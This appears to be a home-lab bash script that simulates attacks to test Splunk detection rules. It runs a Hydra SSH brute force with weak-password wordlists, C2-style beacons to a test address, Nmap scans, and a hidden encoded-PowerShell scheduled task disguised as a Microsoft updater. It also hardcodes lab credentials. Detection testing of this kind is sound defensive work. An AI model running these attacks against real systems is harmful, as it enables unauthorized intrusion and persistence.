#!/usr/bin/env bash
# =============================================================================
# attack-simulator.sh
# MarkKings Group LLC | By Akam Dasi
#
# Description : Generates realistic attack traffic in the MarkKings Group LLC
#               home lab to trigger all five Splunk detection alerts defined
#               in detection-rules/alerts.spl.  Run this script from the Kali
#               Linux attacker machine (192.168.56.100).
#
# WARNING — LAB USE ONLY:
#   This script performs active attack simulations including SSH brute force,
#   network scanning, and PowerShell payload execution via SSH.
#   NEVER run against systems you do not own or have explicit written
#   authorization to test.  Unauthorized use may be illegal under the
#   Computer Fraud and Abuse Act (CFAA) and equivalent laws.
#
# Lab Network:
#   Kali Attacker  : 192.168.56.100  (this machine)
#   Windows Target : 192.168.56.101
#   Linux Target   : 192.168.56.102
#   Splunk SIEM    : 192.168.56.1:8000
#
# Prerequisites (Kali):
#   sudo apt-get install -y hydra nmap sshpass curl netcat-openbsd
#
# Usage:
#   chmod +x attack-simulator.sh
#   ./attack-simulator.sh                        # run all simulations
#   ./attack-simulator.sh --scenario 1           # run only SSH brute force
#   ./attack-simulator.sh --scenario 2           # run only C2 beacon sim
#   ./attack-simulator.sh --scenario all --quiet # suppress banners
# =============================================================================

set -euo pipefail

# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------
KALI_IP="192.168.56.100"
WINDOWS_TARGET="192.168.56.101"
LINUX_TARGET="192.168.56.102"
SPLUNK_IP="192.168.56.1"

# SSH brute force config
SSH_PORT=22
WORDLIST_USERS="/tmp/sim-users.txt"
WORDLIST_PASS="/tmp/sim-passwords.txt"
BRUTE_FORCE_ATTEMPTS=20        # number of failed attempts to generate
SSH_VALID_USER="msfadmin"      # valid user on Metasploitable (for successful login test)
SSH_VALID_PASS="msfadmin"      # Metasploitable default

# C2 beacon simulation config
C2_EXTERNAL_IP="198.51.100.10"  # TEST-NET-3 — RFC 5737, non-routable, safe
C2_PORT=4444
BEACON_COUNT=8
BEACON_INTERVAL=5              # seconds between beacons

# Log file
LOG_FILE="/tmp/attack-sim-$(date +%Y%m%d_%H%M%S).log"

# Scenario selection (default: all)
SCENARIO="all"
QUIET=false

# ---------------------------------------------------------------------------
# Parse arguments
# ---------------------------------------------------------------------------
while [[ $# -gt 0 ]]; do
    case "$1" in
        --scenario)
            SCENARIO="$2"
            shift 2
            ;;
        --quiet)
            QUIET=true
            shift
            ;;
        --help|-h)
            grep '^#' "$0" | head -40 | sed 's/^# \{0,1\}//'
            exit 0
            ;;
        *)
            echo "[!] Unknown argument: $1"
            exit 1
            ;;
    esac
done

# ---------------------------------------------------------------------------
# Helper functions
# ---------------------------------------------------------------------------
log() {
    local msg="[$(date '+%Y-%m-%d %H:%M:%S')] $*"
    echo "$msg" | tee -a "$LOG_FILE"
}

banner() {
    if [[ "$QUIET" == "false" ]]; then
        echo ""
        echo "============================================================"
        echo "  $1"
        echo "============================================================"
    fi
}

step() { log "[STEP] $*"; }
pass() { log "[PASS] $*"; }
warn() { log "[WARN] $*"; }
fail() { log "[FAIL] $*"; }

check_dependency() {
    local tool="$1"
    if ! command -v "$tool" &>/dev/null; then
        warn "Dependency not found: $tool — install with: sudo apt-get install -y $tool"
        return 1
    fi
    return 0
}

confirm_lab() {
    echo ""
    echo "  ████████████████████████████████████████████████"
    echo "  ██  MarkKings Group LLC — Attack Simulator    ██"
    echo "  ██  FOR AUTHORIZED LAB USE ONLY               ██"
    echo "  ████████████████████████████████████████████████"
    echo ""
    echo "  Targets:"
    echo "    Linux  : $LINUX_TARGET"
    echo "    Windows: $WINDOWS_TARGET"
    echo "    Splunk : $SPLUNK_IP"
    echo ""
    echo "  This will generate attack traffic against the above IPs."
    echo "  Only proceed if these are YOUR lab VMs."
    echo ""
    read -r -p "  Type 'simulate' to continue: " confirm
    if [[ "$confirm" != "simulate" ]]; then
        echo "  Aborted."
        exit 0
    fi
}

# ---------------------------------------------------------------------------
# Pre-flight checks
# ---------------------------------------------------------------------------
preflight() {
    banner "PRE-FLIGHT CHECKS"
    step "Verifying running on Kali attacker ($KALI_IP)..."

    local my_ip
    my_ip=$(ip addr show | grep -oP '192\.168\.56\.\d+' | head -1 || echo "unknown")
    if [[ "$my_ip" != "$KALI_IP" ]]; then
        warn "This machine IP ($my_ip) does not match expected Kali IP ($KALI_IP)"
        warn "Proceeding — verify you are on the correct machine"
    else
        pass "Attacker IP confirmed: $my_ip"
    fi

    step "Checking reachability of targets..."
    for host in "$LINUX_TARGET" "$WINDOWS_TARGET" "$SPLUNK_IP"; do
        if ping -c 1 -W 2 "$host" &>/dev/null; then
            pass "Host reachable: $host"
        else
            warn "Host not responding to ping: $host (may still be up)"
        fi
    done

    step "Checking required tools..."
    local missing=0
    for tool in hydra nmap curl nc sshpass; do
        if check_dependency "$tool"; then
            pass "Found: $tool"
        else
            ((missing++))
        fi
    done

    if [[ $missing -gt 0 ]]; then
        warn "$missing tool(s) missing. Some simulations may be skipped."
        warn "Install: sudo apt-get install -y hydra nmap sshpass curl netcat-openbsd"
    fi
}

# ---------------------------------------------------------------------------
# Create wordlists for brute force simulation
# ---------------------------------------------------------------------------
create_wordlists() {
    step "Creating simulation wordlists..."

    # Username list — common targets attackers try
    cat > "$WORDLIST_USERS" <<'EOF'
root
admin
administrator
ubuntu
ec2-user
pi
user
test
oracle
postgres
mysql
deploy
git
nagios
zabbix
ftpuser
service
backup
EOF

    # Password list — common weak passwords
    cat > "$WORDLIST_PASS" <<'EOF'
password
123456
admin
root
letmein
welcome
qwerty
abc123
password1
1234567890
changeme
12345
admin123
pass
test
guest
master
secret
alpine
raspberry
EOF

    pass "Wordlists created: $WORDLIST_USERS, $WORDLIST_PASS"
}

# ===========================================================================
# SCENARIO 1 — SSH Brute Force (T1110.001)
# Triggers Alert 1: SSH Brute Force Detection
# ===========================================================================
simulate_ssh_brute_force() {
    banner "SCENARIO 1 — SSH Brute Force (T1110.001)"
    log "Target: $LINUX_TARGET:$SSH_PORT"
    log "Expected alert: SSH Brute Force Detection (>= 10 failures in 10 min)"

    if ! check_dependency hydra; then
        warn "Hydra not found — using manual SSH loop as fallback"
        simulate_ssh_manual_loop
        return
    fi

    step "Launching Hydra SSH brute force (will generate $BRUTE_FORCE_ATTEMPTS failures)..."
    # -l  : try usernames from file
    # -P  : password list
    # -t 4: 4 parallel threads
    # -f  : stop on first valid credential found
    # -I  : ignore existing restore file
    # -V  : verbose to show each attempt in log
    hydra \
        -L "$WORDLIST_USERS" \
        -P "$WORDLIST_PASS" \
        -t 4 \
        -I \
        -s "$SSH_PORT" \
        ssh://"$LINUX_TARGET" \
        2>&1 | tee -a "$LOG_FILE" | head -60 || true

    pass "SSH brute force simulation complete."
    log "CHECK SPLUNK: index=linux_logs message=\"Failed password*\" | stats count by src_ip"
    sleep 3
}

simulate_ssh_manual_loop() {
    step "Generating $BRUTE_FORCE_ATTEMPTS failed SSH auth attempts via sshpass loop..."
    local count=0
    for user in root admin ubuntu test oracle postgres deploy; do
        for pass_try in wrongpass1 wrongpass2; do
            sshpass -p "$pass_try" ssh \
                -o StrictHostKeyChecking=no \
                -o ConnectTimeout=3 \
                -p "$SSH_PORT" \
                "${user}@${LINUX_TARGET}" \
                exit 2>/dev/null || true
            ((count++))
            log "  Failed attempt $count: ${user}@${LINUX_TARGET}"
            sleep 0.3
        done
        if [[ $count -ge $BRUTE_FORCE_ATTEMPTS ]]; then break; fi
    done
    pass "Generated $count failed SSH attempts."
}

# ===========================================================================
# SCENARIO 2 — C2 Beacon Simulation (T1071.001 / T1571)
# Triggers Alert 4: Unusual Outbound Connection
# ===========================================================================
simulate_c2_beacon() {
    banner "SCENARIO 2 — C2 Beacon Simulation (T1071.001 / T1571)"
    log "Simulating periodic outbound connections to $C2_EXTERNAL_IP:$C2_PORT"
    log "This simulates a C2 implant beaconing from a compromised Linux host"
    log "Using RFC 5737 TEST-NET address (non-routable — will fail at gateway)"

    step "Generating $BEACON_COUNT beacon attempts at ${BEACON_INTERVAL}s intervals..."
    for i in $(seq 1 "$BEACON_COUNT"); do
        log "  Beacon $i/$BEACON_COUNT → $C2_EXTERNAL_IP:$C2_PORT"
        # Use curl with very short timeout — the connection will fail/timeout
        # but the TCP SYN will appear in Sysmon Network logs
        curl \
            --connect-timeout 2 \
            --max-time 3 \
            "http://${C2_EXTERNAL_IP}:${C2_PORT}/beacon?id=LABSIM&seq=$i" \
            &>/dev/null || true
        # Also try nc for non-HTTP C2
        nc -z -w 2 "$C2_EXTERNAL_IP" "$C2_PORT" &>/dev/null || true
        sleep "$BEACON_INTERVAL"
    done

    pass "C2 beacon simulation complete ($BEACON_COUNT attempts)."
    log "CHECK SPLUNK: index=sysmon EventCode=3 DestinationPort=$C2_PORT | table SourceIp DestinationIp DestinationPort"
    sleep 2
}

# ===========================================================================
# SCENARIO 3 — Nmap Port Scan (Reconnaissance context)
# Provides baseline network noise; also useful for tuning
# ===========================================================================
simulate_port_scan() {
    banner "SCENARIO 3 — Port Scan / Reconnaissance"
    log "Running Nmap scan against $LINUX_TARGET and $WINDOWS_TARGET"

    if ! check_dependency nmap; then
        warn "Nmap not available — skipping port scan simulation"
        return
    fi

    step "Running SYN scan against Linux target ($LINUX_TARGET)..."
    nmap -sV -T4 --top-ports 100 "$LINUX_TARGET" \
        -oN "/tmp/nmap-linux-$(date +%H%M%S).txt" \
        2>&1 | tee -a "$LOG_FILE" || true

    step "Running SYN scan against Windows target ($WINDOWS_TARGET)..."
    nmap -sV -T4 --top-ports 100 "$WINDOWS_TARGET" \
        -oN "/tmp/nmap-windows-$(date +%H%M%S).txt" \
        2>&1 | tee -a "$LOG_FILE" || true

    pass "Port scans complete.  Results in /tmp/nmap-*.txt"
    sleep 2
}

# ===========================================================================
# SCENARIO 4 — Simulate Windows Persistence (via SSH to Windows)
# Triggers Alert 5: New Scheduled Task + Alert 2: New Admin Account
# Requires: SSH service running on Windows (OpenSSH), valid credentials
# ===========================================================================
simulate_windows_persistence() {
    banner "SCENARIO 4 — Windows Persistence Simulation (T1053.005 / T1136.001)"
    log "Target: $WINDOWS_TARGET"
    log "Requires: OpenSSH service running on Windows, valid credentials"
    log "NOTE: Set WINDOWS_USER and WINDOWS_PASS environment variables before running"

    local WIN_USER="${WINDOWS_USER:-labuser}"
    local WIN_PASS="${WINDOWS_PASS:-LabPassword1!}"

    if ! check_dependency sshpass; then
        warn "sshpass not found — skipping Windows persistence simulation"
        return
    fi

    step "Testing SSH connectivity to Windows ($WINDOWS_TARGET)..."
    if ! sshpass -p "$WIN_PASS" ssh \
        -o StrictHostKeyChecking=no \
        -o ConnectTimeout=5 \
        "${WIN_USER}@${WINDOWS_TARGET}" "echo connected" &>/dev/null; then
        warn "Cannot connect to $WINDOWS_TARGET via SSH. Skipping Windows simulations."
        warn "Ensure: OpenSSH is installed, firewall allows port 22, credentials are correct."
        warn "Set: export WINDOWS_USER=your_user WINDOWS_PASS=your_password"
        return
    fi
    pass "SSH connection to Windows successful."

    # --- Simulate Suspicious Scheduled Task Creation (Alert 5) ---
    step "Creating suspicious scheduled task (will trigger Alert 5 in Splunk)..."
    local TASK_CMD='schtasks /Create /TN "\MicrosoftUpdater\UpdateCheck" /TR "powershell.exe -NoP -W Hidden -Enc JABjAG0AZAA9AHsAfQA=" /SC ONLOGON /F'
    sshpass -p "$WIN_PASS" ssh \
        -o StrictHostKeyChecking=no \
        "${WIN_USER}@${WINDOWS_TARGET}" \
        "cmd /c $TASK_CMD" 2>&1 | tee -a "$LOG_FILE" || warn "Task creation failed (may need admin)"

    sleep 3

    # Clean up the task
    step "Cleaning up simulated scheduled task..."
    sshpass -p "$WIN_PASS" ssh \
        -o StrictHostKeyChecking=no \
        "${WIN_USER}@${WINDOWS_TARGET}" \
        'cmd /c schtasks /Delete /TN "\MicrosoftUpdater\UpdateCheck" /F' \
        2>&1 | tee -a "$LOG_FILE" || true
    pass "Scheduled task simulation complete (EID 4698 should appear in wineventlog)."

    # --- Simulate Encoded PowerShell (Alert 3) ---
    step "Executing benign encoded PowerShell command (will trigger Alert 3 in Splunk)..."
    # This is base64 for: Write-Output "MarkKings Group Lab Simulation"
    local ENCODED_CMD="VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAE0AYQByAGsASwBpAG4AZwBzACAARwByAG8AdQBwACAATABhAGIAIABTAGkAbQB1AGwAYQB0AGkAbwBuACIA"
    sshpass -p "$WIN_PASS" ssh \
        -o StrictHostKeyChecking=no \
        "${WIN_USER}@${WINDOWS_TARGET}" \
        "powershell.exe -NoP -W Hidden -Enc $ENCODED_CMD" \
        2>&1 | tee -a "$LOG_FILE" || warn "Encoded PS execution failed (non-critical)"
    pass "Encoded PowerShell simulation complete (Sysmon EID 1 should appear)."

    sleep 2
}

# ===========================================================================
# SCENARIO 5 — Verify Splunk is Receiving Events
# ===========================================================================
verify_splunk() {
    banner "SCENARIO 5 — Verify Splunk Event Ingestion"
    log "Checking Splunk search head at http://$SPLUNK_IP:8000"

    if ! check_dependency curl; then
        warn "curl not found — skipping Splunk verification"
        return
    fi

    step "Testing Splunk web interface..."
    local HTTP_CODE
    HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
        --connect-timeout 5 \
        "http://$SPLUNK_IP:8000/en-US/account/login" || echo "000")

    if [[ "$HTTP_CODE" == "200" ]]; then
        pass "Splunk web interface is UP (HTTP $HTTP_CODE)"
    else
        warn "Splunk web interface returned HTTP $HTTP_CODE (may require auth)"
    fi

    step "Testing Splunk API (requires admin credentials)..."
    # Using default admin:MarkKings2024! — adjust if changed
    local API_RESULT
    API_RESULT=$(curl -s -k \
        --connect-timeout 5 \
        -u "admin:MarkKings2024!" \
        "https://$SPLUNK_IP:8089/services/search/jobs" \
        -d "search=search index=linux_logs earliest=-5m | head 1" \
        -d "output_mode=json" 2>/dev/null || echo "API_UNREACHABLE")

    if echo "$API_RESULT" | grep -q "sid"; then
        pass "Splunk REST API responsive — events appear to be flowing"
    else
        warn "Splunk API check: $API_RESULT"
        warn "Manually verify: Go to http://$SPLUNK_IP:8000 → Search → run: index=linux_logs | head 10"
    fi
}

# ---------------------------------------------------------------------------
# Final Summary
# ---------------------------------------------------------------------------
print_summary() {
    banner "SIMULATION COMPLETE — SUMMARY"
    echo ""
    echo "  Log file: $LOG_FILE"
    echo ""
    echo "  VERIFY ALERTS IN SPLUNK:"
    echo "  ┌──────────────────────────────────────────────────────────────────┐"
    echo "  │ Alert 1 — SSH Brute Force                                        │"
    echo "  │   index=linux_logs message=\"Failed password*\"                   │"
    echo "  │   | rex field=message \"from (?P<ip>\\d+\\.\\d+\\.\\d+\\.\\d+)\"   │"
    echo "  │   | stats count by ip | where count >= 10                        │"
    echo "  │                                                                  │"
    echo "  │ Alert 3 — Suspicious Process                                     │"
    echo "  │   index=sysmon EventCode=1                                       │"
    echo "  │   | where match(lower(CommandLine), \"-enc|bypass\")              │"
    echo "  │                                                                  │"
    echo "  │ Alert 4 — Unusual Outbound (C2)                                  │"
    echo "  │   index=sysmon EventCode=3                                       │"
    echo "  │   DestinationIp=198.51.100.10 DestinationPort=$C2_PORT          │"
    echo "  │                                                                  │"
    echo "  │ Alert 5 — New Scheduled Task                                     │"
    echo "  │   index=wineventlog EventCode=4698                               │"
    echo "  └──────────────────────────────────────────────────────────────────┘"
    echo ""
    echo "  Dashboard: http://$SPLUNK_IP:8000/en-US/app/search/markkings_soc"
    echo ""
    echo "  MarkKings Group LLC | By Akam Dasi"
}

# ---------------------------------------------------------------------------
# Main execution
# ---------------------------------------------------------------------------
main() {
    # Always show confirmation unless --quiet
    if [[ "$QUIET" == "false" ]]; then
        confirm_lab
    fi

    preflight
    create_wordlists

    case "$SCENARIO" in
        "1"|"ssh")
            simulate_ssh_brute_force
            ;;
        "2"|"c2")
            simulate_c2_beacon
            ;;
        "3"|"scan")
            simulate_port_scan
            ;;
        "4"|"windows")
            simulate_windows_persistence
            ;;
        "5"|"verify")
            verify_splunk
            ;;
        "all"|*)
            simulate_ssh_brute_force
            simulate_c2_beacon
            simulate_port_scan
            simulate_windows_persistence
            verify_splunk
            ;;
    esac

    print_summary
}

main "$@"
